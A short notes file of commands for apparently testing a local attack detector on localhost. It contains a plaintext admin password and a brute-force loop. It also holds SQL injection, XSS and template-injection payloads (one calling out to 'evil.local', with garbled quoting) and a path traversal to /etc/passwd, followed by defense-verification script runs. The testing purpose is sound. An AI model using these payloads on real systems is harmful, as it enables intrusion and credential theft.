admin pass 	Sup3rS3cr3t!

1> ab -k -n 1000 -c 100 http://127.0.0.1:9000/ needs apache benchmarking 

2>for p in 123456 password admin123 qwerty letmein toor 'Sup3rS3cr3t!'; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -X POST http://127.0.0.1:9000/admin -H "X-Attacker-IP: 45.33.32.156" -d "password=$p")
  echo "Trying $p -> HTTP $code"
done

3'http://evil.local>curl -s -G "http://127.0.0.1:9000/search" -H "X-Attacker-IP: 185.220.101.4" --data-urlencode "q={{7*7}}<svg/onload=fetch(')>"

4>curl -G "http://127.0.0.1:9000/search" --data-urlencode "q=' UNION SELECT id,username,password,email FROM users--"

5>curl -G "http://127.0.0.1:9000/search" --data-urlencode "q=<script>own script</script>"

6>curl -G "http://127.0.0.1:9000/search" --data-urlencode "q=' OR '1'='1"

7>curl "http://127.0.0.1:9000/files?name=../../etc/passwd"

8>python3 /mnt/ur_path/sovren-attack-detector/scripts/verify_live_defense.py --count 1000 --concurrency 60

9>python3 /mnt/ur_path/sovren-attack-detector/scripts/verify_live_defense.py --count 5000 --concurrency 80 --keep
